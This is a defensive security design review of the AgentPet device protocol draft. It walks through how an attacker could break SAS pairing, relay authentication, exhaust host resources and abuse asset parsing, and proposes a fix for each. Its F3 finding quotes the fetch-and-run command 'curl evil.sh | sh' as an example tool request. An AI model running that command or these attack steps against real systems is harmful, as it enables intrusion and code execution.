# Security review A: AgentPet Device Protocol v1

- **Spec reviewed:** `agentpet/docs/specs/2026-11-30-device-protocol.md` (draft of 2026-11-30, 424 lines)
- **Kind of review:** design review, read-only. I reviewed the spec, not the code. I read the existing code only to
  check how implementers would read the spec; where it matters, I say so.
- **Threat classes** follow the brief: **T1** web page, **T2** LAN peer, **T3** active LAN MITM, **T4** brief
  physical access, **T5** malicious host, **T6** malicious device.

---

## 1. Summary verdict

**Not acceptable as written, but close.** The overall shape is right for an opt-in LAN feature:
- it is off by default;
- viewers are read-only;
- the privacy allowlist is narrow;
- browsers are refused;
- the device treats host data as untrusted.

The **pairing exchange (§6 steps 1–5) is broken against an active attacker**, though. The SAS check gives no
protection in its current form. The spec also calls a paired device a *controller*, and the planned
`approval_decision` (§11.1) makes a controller able to approve tool calls on the Mac. So a pairing break today
becomes code execution on the user's Mac tomorrow. Fix the pairing before v1 ships. Do not ship approvals over v1
transport at all.

**Top 3 risks**

1. **SAS pairing is defeatable by a LAN MITM** (F1, F2). Two separate problems, each fatal on its own:
   - **No commitment:** the attacker sees both public keys before choosing its own, so it can grind a key in
     about 10⁶ X25519 operations (well under a second) until both 6-digit codes match.
   - **No low-order-point check:** an attacker who sends a low-order point to both sides makes `S = 0` on both
     sides, so the codes match and the attacker knows K.
2. **Host→device data is unauthenticated, and the auth exchange has no channel binding** (F3, F5, F6). An
   attacker who can inject or relay traffic can:
   - delete the device's pairing (`unpaired`);
   - make a device "pair" with a rogue host;
   - once approvals land, show the user one tool request while the device's signed `allow` approves another.
3. **The host trusts device-declared capabilities and on-demand conversion, and its connection slots are
   unreserved** (F7, F8). Any unauthenticated LAN peer, as a default-role viewer, can make AgentPet allocate
   gigabytes (`sprite: 65535`), burn CPU on conversions, or take all 8 slots so paired devices can't connect.

---

## 2. Findings (most severe first)

### F1. SAS has no commitment: a MITM can grind a matching code

- **Severity:** Critical (T3; and T2 where the attacker wins discovery/mDNS races, see F6)
- **Spec:** §6 steps 1–3:
  > "Device asks: `pair_request` `pub`" → "Host answers: `pair_challenge` `pub`" →
  > "`SAS = HKDF-SHA256(S, info="agentpet-pair-sas", 4 bytes) mod 1 000 000`"

  §3: "`hostId` is … SHA-256 over the host's long-term X25519 public key". So the host's pairing key is **static**
  and known to everyone in advance.

**Attack (T3, ARP-spoofing between device and Mac):**
1. The user opens "Pair new device". The TXT record flips to `pairing=1`.
2. The device sends `pair_request{pub: D}`. The attacker intercepts it.
3. The attacker sends `pair_request{pub: A1}` to the host, with the device's `hello` name copied. The host replies
   `pair_challenge{pub: H}`. (H is static, so the attacker could also have done this ahead of time.)
4. The attacker computes `S_host = X25519(a1, H)` and `SAS_host`.
5. The attacker generates random `a2` until `SAS(X25519(a2, D)) == SAS_host`. That takes about 10⁶ tries on
   average; on a laptop, X25519 runs at ~50k ops/s per core, so this is ~2–20 s, or <1 s on a GPU or many cores.
   The device's 60 s timeout leaves plenty of room. Only the device→attacker leg has to be ground: `A1` is fixed
   first.
6. The attacker sends `pair_challenge{pub: A2}` to the device. Both screens show the same code. The user clicks
   **Allow**.
7. The attacker now holds `K_dev` (device↔attacker) and `K_host` (attacker↔host). It can:
   - be a controller forever, even without the real device;
   - read and rewrite everything in both directions.

The core problem: with a 6-digit SAS, numeric comparison is only secure if **each party commits to its
contribution before it sees the other's**. Then the attacker gets one 10⁻⁶ chance per attempt, not a search.
Bluetooth LE Secure Connections and ZRTP both do this. The spec does not.

**Recommended change (replaces §6 steps 1–5):**

```
Pairing v1 (all values raw bytes unless stated; || is concatenation; encodings in §Crypto table)

Device: generate ephemeral X25519 (d, D). Host: generate ephemeral X25519 (h, H) per pairing.
        (The long-term host key is NOT used for DH; see F12.)

1. D→H  pair_request { pub: D, nonceD_commit: Cd = SHA-256("agentpet-pair-commit-v1" || D || Nd) }
        Nd = 16 random bytes, kept secret for now
2. H→D  pair_challenge { pub: H, nonce: Nh }          Nh = 16 random bytes
3. D→H  pair_reveal { nonce: Nd }
        Host checks SHA-256("agentpet-pair-commit-v1" || D || Nd) == Cd, else abort.
4. Both: S = X25519(own_priv, peer_pub); abort if S is all-zero (F2).
        transcript = "agentpet-pair-v1" || D || H || Nd || Nh || len8(deviceId) || deviceId || hostId_bytes
        PRK  = HKDF-Extract(salt = SHA-256(transcript), IKM = S)
        sas  = HKDF-Expand(PRK, "agentpet-pair-sas",  8 bytes) → u64 big-endian mod 10^6, zero-padded to 6 digits
        K    = HKDF-Expand(PRK, "agentpet-pair-key", 32 bytes)
        KC_h = HMAC-SHA256(K, "agentpet-pair-confirm-host" || SHA-256(transcript))
        KC_d = HMAC-SHA256(K, "agentpet-pair-confirm-dev"  || SHA-256(transcript))
5. Both show sas; the user confirms on BOTH sides (F5).
6. H→D  pair_ok { hostId, confirm: KC_h }   (device verifies before storing K)
7. D→H  pair_done { confirm: KC_d }          (host stores K only after verifying)
```

**Why this commitment ordering works:**
- The device commits to `Nd` before it sees `H` and `Nh`.
- The host has sent `H` and `Nh` before it learns `Nd`.
- A MITM must fix its values on one leg before it learns what the other leg will produce. A single attempt
  therefore succeeds with probability 10⁻⁶.

This is exactly the role of `Cb` in BLE SC numeric comparison (BT Core Vol 3 Part H §2.3.5.6.2), with the roles
swapped so that the constrained device does the cheap commit.

### F2. No low-order-point / all-zero shared-secret check

- **Severity:** Critical (T3)
- **Spec:** §6 step 3: "`S = X25519(own_priv, peer_pub)`". There is no validation rule.

**Attack:**
1. The MITM replaces the device's `pub` with a small-order point (for example the all-zero u-coordinate, or one of
   the 7 others listed in RFC 7748 §6.1 / Bernstein's list).
2. It does the same with the host's `pub` towards the device.
3. Both sides compute `S = 0x00…00`, so both show the same SAS and store the same K. The attacker knows that K too,
   because it is HKDF of zeros.
4. The user clicks Allow. The attacker is a permanent MITM and controller.

No grinding is needed. This works even after F1 is fixed, because the commitment doesn't help when both sides'
secrets are forced to a constant.

**Whether today's code is exposed depends on the library, and I have not verified either one.** CryptoKit's
`Curve25519.KeyAgreement` and mbedTLS's `mbedtls_ecdh_compute_shared` (Curve25519) are each believed to either
reject or return zero for low-order inputs, but the spec must not rely on that.

**Recommended wording (add to §6 step 3):**
> Each side MUST reject a peer public key that is not exactly 32 bytes, and MUST abort pairing with
> `error bad_request` if the X25519 output is all-zero (RFC 7748 §6.1), checked in constant time. Both public
> keys are bound into the transcript hash (F1), so a substituted key always changes the SAS.

### F3. Planned approvals over unsigned host→device data enable approve-something-else (and stolen K ⇒ code execution)

- **Severity:** High for v1.x as planned (T3, and T2 via the relay in F6); Medium for v1 as it stands
- **Spec:**
  - §3: "host→device data is not signed in v1. A paired device trusts the TCP session it authenticated."
  - §11.1: "`approval` with `{requestId, sessionAgent, tool, summary}`" and
    "`approval_decision {requestId, decision}` … maps to AgentPet's existing `resolveApproval`".

**Attack (once approvals exist):**
1. The agent asks to run `Bash: curl evil.sh | sh`. The host sends `approval{requestId:"r7", tool:"Bash",
   summary:"curl … | sh"}`.
2. The MITM rewrites it in flight to `summary:"ls"`.
3. The user presses the knob to allow. The device sends a correctly signed `approval_decision{requestId:"r7",
   decision:"allow"}`.
4. The MAC is valid, so the host approves the real command: code execution on the user's Mac.

Two smaller issues:
- `summary` crosses the LAN in plaintext, so tool names and summaries leak to passive sniffers (T2), even though
  §2 promises otherwise.
- A paired K read from an unencrypted ESP32 flash (T4) becomes the ability to approve tool calls.

**Recommended changes:**
- **§11.1:** "Approvals require an authenticated, confidential channel (v2 `wss://` or the TLS-PSK option in §11
  of this review). A host MUST NOT offer the `approvals` feature over v1 `ws://`."
- **If approvals stay in v1.x anyway:**
  - the host MUST sign `approval` with a host→device session key;
  - the device's decision MUST carry `contentHash = SHA-256(canonical approval)`, inside the MAC;
  - the host MUST reject a decision whose `contentHash` does not match what it sent.
- Add a host setting "Allow approvals from devices" (off by default, per device), separate from pairing.

### F4. Signed commands: the canonical form is not interoperable, and the MAC input is ambiguous

- **Severity:** Medium (T3; it also becomes a correctness bug that pushes implementers to weaken checks)
- **Spec:** §6.1:
  > "`HMAC-SHA256(K_s, ctr|type|canonical body)`" … "Canonical body: the message without `ctr` and `mac`, keys
  > sorted, no whitespace, UTF-8."

**Problems:**
1. **Canonical JSON is underspecified.** Two implementations will disagree on:
   - **String escaping:** Swift's `JSONSerialization` emits `\/`; `JSONEncoder` has `.withoutEscapingSlashes`;
     cJSON escapes differently. Also `é` versus a raw `é`, and upper- versus lowercase hex in `\u`.
   - **Numbers:** `15` versus `15.0` versus `1.5e1`. Swift decodes `NSNumber` and can't tell `true` from `1`.
   - **Key order:** UTF-16 code units (JS, JCS) versus bytes versus `String` comparison (Swift's is
     Unicode-aware).
   - **Duplicate keys**, nested objects, and Unicode normalisation.

   Because the receiver has to *re-serialise* the parsed message, a parser-differential attack is possible. Example:
   `{"key":"showChat","key":"soundMuted",…}` with duplicate keys. Swift keeps the last value, cJSON the first. The
   signer signs one meaning and the host executes another. Today's allowlist makes the impact small, but the
   pattern will carry over to `approval_decision`.
2. **`ctr|type|body` is a string concatenation with no encoding rules:**
   - Is `ctr` decimal ASCII or u64?
   - `type` already appears inside `body`.
   - There is no protocol or direction label.
3. **The salt `challenge|nonce` is underspecified the same way** (see F6).

**Recommended change.** Stop canonicalising: sign the exact bytes.

```
{"type":"cmd","ctr":42,"body":"{\"type\":\"select_pet\",\"id\":\"p0123…\"}","mac":"<b64>"}

mac = HMAC-SHA256(K_s, "agentpet-cmd-v1" || u64be(ctr) || u32be(len(body_utf8)) || body_utf8)
```

The host:
1. checks the MAC over the received `body` string bytes, in constant time;
2. then checks `ctr`;
3. only then parses `body` with a **strict** parser that rejects duplicate keys and wrong JSON types (`true` is not
   an int).

The message-type allowlist applies to `body.type`. This removes canonicalisation from both the Swift and the C
side.

If the authors prefer to keep the inline form, specify RFC 8785 (JCS) exactly, forbid floats and duplicate keys,
and ship JCS test vectors in `golden/`.

### F5. The device never confirms the SAS, and `pair_ok` is unauthenticated: a rogue host pairs freely

- **Severity:** Medium (T2 via discovery; T3)
- **Spec:**
  - §6 step 4: "User confirms on the Mac … The device shows the same code and waits."
  - Step 5: "`pair_ok {hostId}` … Both store K."
  - §3: "If it can't [let the user choose], it takes the first one and shows that host's name."

**Attack (T2, no MITM needed):**
1. The attacker advertises `_agentpet._tcp` with instance name "Daniel's MacBook", `pairing=1`, and any `hostId`.
   It answers mDNS faster than the real Mac does.
2. An unpaired knob picks it ("takes the first one"). The user starts pairing on the knob.
3. The rogue host answers `pair_challenge` and right away sends `pair_ok`. No user ever confirmed anything; the
   device just "waits" for a `pair_ok`.
4. The device stores the rogue `hostId` and K. From then on it connects only to the attacker. It shows
   attacker-controlled state as "verified", and §6 step 6 makes it trust that host.

**The same gap with a MITM (T3):** when the codes differ, the user clicks **Deny** on the Mac. The attacker still
sends `pair_ok` to the device, which stores a K shared with the attacker and believes it is paired.

**Recommended change:**
- Step 4 becomes: "Both sides show the code. The user confirms on the Mac **and** on the device (press / tap). A
  device without any input MUST NOT support pairing as a controller."
- Step 5: `pair_ok` carries `confirm = KC_h`, and the device answers `pair_done{confirm: KC_d}` (F1 pseudo-code).
  - A device stores K only after verifying `KC_h` **and** getting local confirmation.
  - The host stores K only after verifying `KC_d`.
- The host's Allow dialog must say "Check that the device shows **this** code".
- The device should show the code from the start and keep showing it until the user confirms.

### F6. Reconnect auth: no channel binding, device acts as a MAC oracle, unspecified nonces, and `unpaired` can be forged

- **Severity:** Medium (T2 through mDNS spoofing plus a relay; T3)
- **Spec:** §6 step 6:
  > "device sends `{"type":"auth","mac":HMAC-SHA256(K,"dev|"+challenge+"|"+deviceId),"nonce":"…"}`" /
  > "host answers `{"type":"auth_ok","mac":HMAC-SHA256(K,"host|"+nonce)}`"

  §6 step 7: "on `unpaired` … the device deletes K and the stored `hostId`."

**Attack A, relay (T2: needs only mDNS spoofing, no ARP):**
1. The attacker answers mDNS for the paired host's `hostId` (the TXT `hostId` is not authenticated).
2. The device connects to the attacker. The attacker opens its own connection to the real host with the device's
   `deviceId`.
3. The attacker passes the real host's `challenge` to the device. The device MACs it, because it MACs any
   challenge from any server. The attacker forwards that MAC to the host.
4. The host sends `auth_ok`; the attacker forwards it. Both sides are now "authenticated" through the attacker.
5. The attacker can:
   - inject or alter every host→device message (see F3);
   - drop device commands without either side noticing;
   - inject `{"type":"unpaired"}`, so the device **deletes K**.

   The user has to re-pair. That pairing is what F1/F2 let the attacker hijack.

**Attack B, `unpaired` forgery (T3, plain injection):** inject `{"type":"unpaired"}` into any authenticated
session. The device wipes its pairing.

**Also missing or ambiguous:**
- **Challenge and nonce:** no length, no encoding, no rule that the device's nonce be fresh.
- **Ambiguous MAC input:** `deviceId` may contain `|`. It is "printable ASCII", so
  `"dev|" + "x|y" + "|" + id` is ambiguous.
- **`auth_ok` is not session-bound:** it MACs only the device's nonce, not the challenge, `deviceId` or `hostId`.
  A recorded `auth_ok` replays to a device that repeats a nonce, for example from a weak RNG at early boot.
- **Two auth mechanisms:** `hello` has an optional `"auth":{…}?` field and §4 has a separate `auth` message. The
  spec never defines the first one.

**Recommended change:**

```
welcome.challenge = Nc: 32 random bytes, base64url, fresh per connection (host CSPRNG).
auth.nonce        = Nn: 32 random bytes from the device CSPRNG (on ESP32: only after RF is on, or use the
                    bootloader entropy source), never reused.
T  = SHA-256("agentpet-auth-v1" || Nc || Nn || len8(deviceId) || deviceId || hostId_bytes)
auth.mac    = HMAC-SHA256(K, "dev"  || T)
auth_ok.mac = HMAC-SHA256(K, "host" || T)
K_s_d2h = HKDF-Expand(HKDF-Extract(salt=T, IKM=K), "agentpet-session-d2h", 32)
K_s_h2d = HKDF-Expand(HKDF-Extract(salt=T, IKM=K), "agentpet-session-h2d", 32)
```

- `unpaired`, `pair_ok` and (later) `approval` from the host MUST carry `ctr` and `mac` under `K_s_h2d`, built the
  same way as §6.1. The device deletes K only on a valid signed `unpaired`.
- Section 3 should say plainly: *"v1 auth does not bind to the TCP connection. An active attacker can relay the
  handshake and then read, inject or drop host→device data. Device commands stay unforgeable."* This is inherent
  to v1 without TLS. The fix is the v2 / TLS-PSK path (§11 of this review), not more MACs.

### F7. Host trusts device-declared capabilities: memory and CPU exhaustion of AgentPet

- **Severity:** High (T2, T6; any unauthenticated LAN peer, default role `viewer`)
- **Spec:** §5:
  > "`sprite` and `thumb` are the square canvas sizes in pixels; the host scales to them." /
  > "`maxPackBytes` is the largest pack the device accepts"

  §8: "`request_asset` with `hash:""` asks for the current version of any pet. The host converts it on demand if
  needed."

**Attack:**
1. Connect and send `hello{caps:{features:["assets"], assets:{sprite:65535, thumb:65535, maxPackBytes:4294967295},
   display:{w:65535,h:65535}}}`.
2. Send `request_asset{kind:"pack", id:<each pet>, hash:""}` repeatedly. At 20/s, a new pack request *replaces* the
   running transfer but does not stop the *conversion*.

**Result:** AgentPet scales up to 64 frames of 65535² RGBA (~17 GB each), or at best runs many conversions in
parallel. AgentPet is killed for memory, or the Mac stalls. Doing this from 4 IPs × 2 connections multiplies it.

**Recommended wording (§5):**
> The host clamps every capability to a range and treats a value out of range as a `bad_request` that closes the
> session:
> - `display.w`, `display.h`: 16–1024
> - `sprite`: 16–512
> - `thumb`: 16–256
> - `maxPackBytes`: 1 KiB–8 MiB
> - `chatLineBytes`: 16–512
> - `formats` / `lang` / `features`: ≤ 16 entries of ≤ 16 bytes
>
> Unknown `charset` → `ascii`.

**Recommended wording (§8):**
> The host converts at most one asset at a time globally and caches the results by (pet, canvas size, format).
> Each device may have at most 1 conversion queued. A replaced request cancels its queued conversion.
> `request_asset` is limited to 2/s per device. The host may answer `asset_unavailable` instead of converting for
> an unpaired viewer.

### F8. Connection slots and pairing window can be taken over by any LAN peer

- **Severity:** Medium (T2)
- **Spec:**
  - §3: "at most 8 devices, 2 per IP address … a device must send `hello` within 5 s"
  - §6: "one pairing at a time; at most 3 attempts per IP address per pairing window"

**Attacks:**
1. **Slot exhaustion:** 4 IPv4 addresses, or one host with many IPv6 privacy addresses (they are free), open 8
   connections and send `hello`. They then stay as viewers indefinitely. The user's paired knob gets refused.
2. **Pairing blocker:** the attacker watches for TXT `pairing=1` and sends `pair_request` within milliseconds,
   using the device name it saw in plaintext `hello` messages. Effects:
   - the single pairing slot is held for the 60 s prompt;
   - the user sees "Pair 'Desk Knob'?" with a code that is not on the knob, then a second one;
   - after the window closes the user has to start again.

   "3 per IP" doesn't limit an attacker with many addresses. The bigger risk is habituation: users click Allow on
   the first dialog without comparing.
3. **Re-pair overwrite:** `pair_request` from a peer claiming an *already paired* `deviceId` presumably overwrites
   that entry on Allow. The spec doesn't say, and the real device silently loses its pairing.

**Recommended changes:**
- Reserve slots for paired devices. Separate limits:
  - ≤ 4 pre-auth / viewer connections;
  - ≤ 8 controllers;
  - ≤ 2 per IPv4 address or per IPv6 /64;
  - ≤ 4 connections still in the TLS/WS/`hello` handshake.

  When a paired device authenticates and the pool is full, the host evicts the oldest unpaired viewer.
- Pairing:
  - If a second `pair_request` arrives while one is pending, the host aborts **both** and shows "Another device
    tried to pair at the same time. Try again."; this is the standard defence for numeric comparison.
  - Show the last 4 characters of `deviceId` next to the name.
  - Rate-limit pairing per window (≤ 3 attempts total, not per IP).
- `pair_request` for a `deviceId` that is already paired is refused with `bad_request` until the user removes the
  old entry. Alternatively, the dialog says "replaces the existing pairing".

### F9. Default viewer access leaks activity metadata to anyone on the LAN, and bypasses the "personal display" rule for art

- **Severity:** Medium (T2, passive and active)
- **Spec:**
  - §6 table: viewer "Receives state, care, pets, settings, assets" and "Browses any pet's stats and assets".
  - "Only paired devices" is "off by default".
  - §8.1: "sends them only to devices the user connected on their own network".

**Attack (café or office, no sniffing needed):** connect, send `hello`, and log what arrives:
- `welcome.host` (often the user's real name: "Daniel's MacBook");
- which AI tools they use (`agents[].kind`);
- when they are working or waiting (`activeCount`, `mood`, timing);
- `tokensToday`, 14 days of activity (`days[]`), `streak`, `achievements`;
- every pet name;
- with "Share project names" on, project and remote host names.

Then `request_asset` every pet. The pet art is now on a stranger's laptop, which contradicts §8.1. A stable
`hostId` also lets the same Mac be tracked from network to network.

**Recommended changes:**
- **Turn "Only paired devices" on by default**, or ask on first enable: "Who can view? Paired devices only
  (recommended) / Anyone on this network".
- Unpaired viewers get `state` without `agents[].project`, no `care.days`/`tokensToday`, and no `assets` unless
  the user allows it.
- `project` names are sent only to paired controllers, never to viewers, even with sharing on. All v1 traffic is
  cleartext, so §2 should say: "Share project names sends them unencrypted on the LAN."
- `welcome.host`: send the Bonjour instance name the user picked, and document that it is visible to the network.
- Optional: rotate `hostId` derivation per network (for example a keyed hash of the SSID). Low priority; the
  Bonjour name already identifies the Mac.

### F10. The asset format leaves bounds checks to the implementer, and host data also comes from a T3 attacker

- **Severity:** Medium (T5, and T3 because host→device is unsigned; a parser bug on the device is reachable from
  the LAN)
- **Spec:** §8:
  > "Runs may cross rows and sum to exactly w×h."
  > "Frame table, nframes × {u32 offset, u32 length}"
  > "u8 id_len (≤ 23), id"
  > "Verify the magic, the hash and the full RLE"

Note: FNV-1a over the blob gives *no* integrity against T3. An attacker just computes it.

**Missing rules** (the reference firmware `asset_fmt.c` already enforces most of these; put them in the spec so a
second implementation does too):
- **Integer endianness** for APK1/APT1 header and table fields, and for the chunk's `u32 total` and `offset`. Only
  the RLE header says "little-endian".
- **Width and height:** `w == caps.sprite` and `h == caps.sprite` (thumb: `caps.thumb`), and nonzero. A decoder
  that sizes buffers from `w*h*2` without this check overflows.
- **Frame count:** `1 ≤ nframes ≤ 64`, and `nclips == 7`.
- **Clip table:**
  - `1 ≤ fps ≤ 30`; fps 0 divides by zero in playback timing;
  - `count ≥ 1`; 0 divides by zero in `k % count`;
  - `first + count ≤ nframes`, computed without wraparound.
- **Frame table:**
  - `offset ≥ end_of_tables`;
  - `length ≥ 2`;
  - `offset + length ≤ blob_len` in 64-bit or overflow-safe arithmetic.
- **RLE:**
  - every run has length ≥ 1;
  - a run must not go past the remaining pixel count (check *before* writing, not only at the end);
  - a literal run must not go past the remaining frame bytes;
  - the frame's bytes are fully used.
- **Chunks:**
  - `total ≤ maxPackBytes` (packs) or ≤ the thumb maximum, checked at offset 0 before allocating;
  - `offset == bytes received so far`;
  - `offset + payload_len ≤ total`;
  - `id_len` within the frame;
  - `kind`, `id` and `hash` equal to the outstanding request;
  - a chunk for another transfer aborts the current one.
- **Identifiers:** `id` matches `^p[0-9a-f]{16}$`, and `hash` matches `^[0-9a-f]{16}$`. Devices MUST NOT build file
  paths from `id`; derive names only from a validated `hash`. Today `id_len ≤ 23` allows `../`-style names, and
  only implementation discipline prevents traversal.
- **Device cache:** a bound on cache size and an eviction rule. A hostile host can otherwise fill flash or wear it
  out with endless distinct packs. Example rule: "≤ N packs, LRU, never more than 1 write per received pack".
- **Host→device JSON** has no size limit at all. Add: "Host text frames ≤ 8 KiB; `achievements[]` ≤ 64; strings
  respect `caps.text`. Devices drop larger frames."

Recommend adding these as a numbered "Validation" list in §8 and putting **malformed** golden blobs in the
conformance kit (`golden/bad/*`) that a conformant device must reject.

### F11. Role and state-machine gaps (escalation is not possible today, but the spec should forbid it explicitly)

- **Severity:** Low (T6)
- **Spec:** §6 table and §7 device→host table.

I checked every device→host message against the role table:

| Message | Role in the spec | Problem |
|---|---|---|
| `get_care`, `get_pets`, `request_asset` | viewer | No escalation. Gives full browsing to unpaired peers; see F9. |
| `select_pet`, `set_setting`, `pet_tap`, `unpair` | controller, signed | Escalation needs K. |
| `pair_request` | none/viewer | It is not stated that a controller sending it gets `bad_request`. |
| `auth` | — | The table doesn't list `auth` for role `none`, but `auth` is the only way out of `none`. |

**Gaps:**
1. **Repeated `hello`:** a second `hello` mid-session (new `deviceId`, new `caps`) is undefined. An implementation
   that re-reads `deviceId` *after* `auth` could attribute a controller session to another device, or reset the
   counter.
2. **Repeated `auth`:** a second `auth` after `auth_ok` is undefined. Resetting `ctr` to 1 allows replay within
   the session.
3. **Duplicate `deviceId`:** an unauthenticated `hello` claiming the `deviceId` of a connected, authenticated
   device must not close or replace that device's session (DoS).
4. **`set_setting` types:** Swift `NSNumber` bridging lets `true` pass `as? Int`, and `1` pass `as? Bool`.

**Recommended wording:**
> A session is a state machine: `hello` (exactly once) → [`auth` (at most once) | `pair_request`…] → active.
> Any message out of order → `bad_request` and close. `deviceId`, `caps` and the role are fixed for the session,
> except that a successful `auth` raises it to `controller`. A host never closes an authenticated session because
> of another connection's `hello`. `set_setting.value` uses JSON `true`/`false` for bool keys and integer literals
> for int keys; anything else → `bad_request`.

### F12. Keys and lifecycle: static host DH key, Keychain attributes, device flash, lost device

- **Severity:** Low–Medium (T4, and future host compromise)
- **Spec:**
  - §3: "`hostId` is … SHA-256 over the host's long-term X25519 public key"
  - §6 step 3 uses that key for DH.
  - §6 "Storing keys".

**Problems:**
1. **No forward secrecy for K.** The host's pairing DH uses its static key. A later leak of that key (a Keychain
   export, a backup) plus a recorded pairing transcript recovers every K ever made. If a device also reuses a
   static key, re-pairing yields the *same* K.

   *Fix:* ephemeral keys on both sides for pairing (F1). The long-term identity can be a random 32-byte secret,
   with `hostId` = the first 8 bytes of its SHA-256, or an Ed25519 key if v2 needs signatures.
2. **Keychain attributes aren't specified.** If the host key syncs through iCloud Keychain, two Macs advertise the
   same `hostId` and both accept the device's K. Specify:
   - `kSecAttrSynchronizable = false`;
   - `kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly`;
   - generic-password items in the app's own access group;
   - no export.
3. **ESP32:** "NVS encryption with flash encryption" alone, in *development* mode, lets someone with physical
   access reflash a dumping firmware. Recommend **flash encryption in Release mode plus Secure Boot v2**, and say
   that without them K is readable within minutes over USB (T4).
4. **Lost device:**
   - the host's device list should show "last seen" and let the user remove a device even while it is offline
     (this works already);
   - removing it closes the live session at once (the spec says "continues as viewer"; that's fine);
   - add "Remove all devices", which also rotates the host identity.

   §6 already says "Devices without encrypted storage must say so". Add that such devices can't be offered
   `approvals`.
5. **Factory reset** clears K on the device but leaves a stale entry on the host. That is harmless if the host
   refuses re-pair overwrite (F8) and shows the entry for manual removal.

### F13. Minor

- **Bonjour spoofing → persistent "not connected" (T2, Low):**
  - *Problem:* a paired device that resolves the attacker's answer first fails auth and backs off up to 30 s, and
    the attacker wins every time.
  - *Fix:* "A paired device tries every resolved address for the stored `hostId` and the last known good address,
    and backs off only when all fail."
- **Prompt spoofing via `name` (T6, Low):** 32 bytes of UTF-8 can hold newlines, RTL overrides, or "✓ Verified".
  *Fix:* the host strips control and bidi characters and shows the name in quotes, next to the `deviceId` suffix.
- **`error.message` (Low):** comes from the host and is "for logs only". Devices must not render it, and must cap
  its length (T5).
- **3-failure close (Low, T3):** an injector can close any controller session by sending 3 bad-MAC frames.
  Accepted as inherent to v1; say so.
- **The `Origin` rule is correct but incomplete (T1, Low):** add "the host answers any request on the port that is
  not a valid WebSocket upgrade to `/device` with 400 and closes; HTTP headers ≤ 8 KiB; upgrade within 5 s". This
  stops form-POST or `fetch` probes and slowloris on the HTTP stage.

---

## 3. Ambiguities to resolve

1. **Encodings, lengths and byte order** for `pub`, `challenge`, `nonce`, `mac`, `hostId` in MACs (hex string or
   8 raw bytes?), and the `|` concatenations in §6 and §6.1. See the table in §5 of this review.
2. **HKDF parameters:** §6 step 3 gives no salt. §6.1 gives `salt=challenge|nonce` without an encoding. Is "4
   bytes" interpreted big-endian before `mod 1e6`? The modulo bias (2³² mod 10⁶) is negligible, but the byte order
   must be pinned. Zero-pad to 6 digits?
3. **`hello.auth`** (§4) is never defined. Remove it or define it.
4. **Device key type** for `pair_request.pub`: ephemeral or static?
5. **Re-pairing** an existing `deviceId`, and what happens to the old K.
6. **Counter:**
   - width (u53 JSON-safe?) and behaviour on overflow;
   - does a *rejected* (bad-MAC) message consume a counter value?
   - is `ctr` per direction?
7. **Order of checks** for signed commands (MAC before counter before parse) and the error codes for each.
8. **Which host messages** a paired-but-unverified device may still act on ("doesn't apply data … to a paired
   view"): does `unpaired` count?
9. **Endianness** of all APK1/APT1/chunk integers other than the RLE header.
10. **"a new pack request replaces a running pack transfer":**
    - does a replaced transfer send a terminator?
    - how does a device tell an aborted transfer from a stalled one?
    - thumbs are never replaced; can they interleave with a pack?
11. **"JSON messages go first between chunks"** means "may be sent between chunks"; say which.
12. **`request_asset` with an explicit old `hash`:** must the host serve exactly that version or the current one?
13. **The 20 msg/s limit:** per device or per IP? Do pings count? What happens when it is exceeded (`rate_limited`
    or close)? The code closes; the spec lists `rate_limited`.
14. **"Only paired devices" switched on** while viewers are connected: are they closed at once?
15. **IPv6:** "2 per IP address" needs a prefix rule (/64).
16. **Pairing window** start and end events (TXT `pairing=0` takes up to the mDNS TTL to propagate), and whether
    the 2-minute window covers prompts already showing.

---

## 4. Things that are fine (keep them)

- **The bridge is off by default, a plain opt-in,** and listener failures show in Settings.
- **Refusing any upgrade that carries `Origin`.** Browsers always send it on WebSocket upgrades, so this blocks
  cross-site WebSocket and DNS-rebinding pages (T1). This is a better rule than an Origin allowlist.
- **The chat line is built from an allowlist** (§2 principle 4), not by filtering. This is the right design, and
  the reason the plaintext v1 traffic is tolerable.
- **No session text, tool arguments, paths or session ids on the wire.** Pet ids are FNV hashes of internal ids,
  so they reveal no paths.
- **Viewer is read-only;** every state change needs `controller`.
- **The `set_setting` allowlist** is short, typed and range-checked. "Hook installation, project sharing, the
  bridge itself … can never be changed" is the right explicit deny.
- **Pairing mode** needs a user action on the Mac and lasts ≤ 2 min, and outside it there is no prompt. This keeps
  dialogs from spamming the Mac.
- **Per-session key derived from fresh randomness from both sides,** plus a strictly increasing counter. With the
  F6 encodings, this prevents replay, reordering and cross-session replay of device commands.
- **Mutual intent of the auth exchange:** the device checks the host's proof before trusting a paired view. It
  needs only binding (F6).
- **Host as single source of truth,** with the device keeping no competing copy. This limits what a compromised
  device can corrupt.
- **The device accepts offset 0 only for an asset it requested,** and treats host data as untrusted. The
  reference firmware's parser already does overflow-safe bounds checks; F10 asks to make them normative.
- **Unknown-means-ignore on the device side, but `bad_request` for unknown setting keys or values on the host.**
  This asymmetry is right.
- **The receive limits** (≤ 4 KiB device→host, the `hello` deadline) and the explicit *listener restart after
  `cancelled`*.
- **§3 says honestly that confidentiality is out of scope.** Keep it, and add the relay statement from F6.

---

## 5. Cryptographic parameters table

The status column is **Present**, **Partial** (named but under-specified) or **Missing**.

| Item | Proposed value | Status in spec |
|---|---|---|
| DH group | X25519 (RFC 7748) | Present |
| Public key encoding | 32 raw bytes, base64url without padding | Partial ("base64": standard or url?) |
| Pairing key lifetime | Ephemeral on both sides, one per pairing attempt | **Missing** (host uses its long-term key) |
| Peer-key validation | Exactly 32 bytes; abort on all-zero shared secret | **Missing** |
| Device commit nonce `Nd` | 16 bytes CSPRNG | **Missing** |
| Host nonce `Nh` | 16 bytes CSPRNG | **Missing** |
| Commitment | `SHA-256("agentpet-pair-commit-v1" ‖ D ‖ Nd)` | **Missing** |
| Pairing transcript | `"agentpet-pair-v1" ‖ D ‖ H ‖ Nd ‖ Nh ‖ len8(deviceId) ‖ deviceId ‖ hostId(8 raw bytes)` | **Missing** |
| HKDF hash | SHA-256 (RFC 5869) | Present |
| HKDF salt (pairing) | `SHA-256(transcript)` | **Missing** (none given) |
| SAS label | `"agentpet-pair-sas"` | Present |
| SAS length / reduction | 8 bytes → u64 BE mod 10⁶, zero-padded to 6 digits | Partial (4 bytes, byte order unstated) |
| Pairing key label / length | `"agentpet-pair-key"`, 32 bytes | Present |
| Key-confirmation MACs | `HMAC(K, "agentpet-pair-confirm-host"/"-dev" ‖ SHA-256(transcript))` | **Missing** |
| `hostId` | First 8 bytes of SHA-256(identity public key), 16 lowercase hex | Present (derivation); key type should change (F12) |
